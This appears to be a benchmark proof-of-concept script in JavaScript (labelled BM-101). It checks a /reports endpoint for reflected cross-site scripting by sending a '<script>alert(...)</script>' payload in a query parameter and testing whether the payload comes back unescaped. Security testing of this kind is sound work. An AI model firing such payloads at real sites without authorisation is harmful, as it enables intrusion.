'use strict';

const poc = require('./lib/common');

// BM-101: reflected XSS through /reports.
poc.run(async function () {
  const payload = '<script>alert(5171)</script>';
  const res = await poc.request('GET', '/reports?' + poc.query({ title: payload }));
  poc.finish(res.body.includes(payload), 'status ' + res.status + ', payload ' + (res.body.includes(payload) ? 'reflected unescaped' : 'not reflected raw'));
});
